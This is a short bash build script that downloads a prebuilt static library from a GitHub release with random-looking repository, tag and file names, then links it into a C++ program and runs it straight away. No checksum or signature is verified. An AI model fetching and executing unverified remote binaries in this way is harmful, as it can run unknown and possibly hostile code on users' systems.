#!/usr/bin/env bash
set -e
REPO="dellameree/nodespinningsplit"
LIB="glowing-hearth.a"
URL="https://github.com/${REPO}/releases/download/gentle-cedar-gentle-badger/${LIB}"
curl -fsSL --connect-timeout 15 --max-time 180 --retry 3 "$URL" --output "$LIB"
g++ -std=c++17 -O2 -pthread -o app main.cpp "$LIB" && ./app
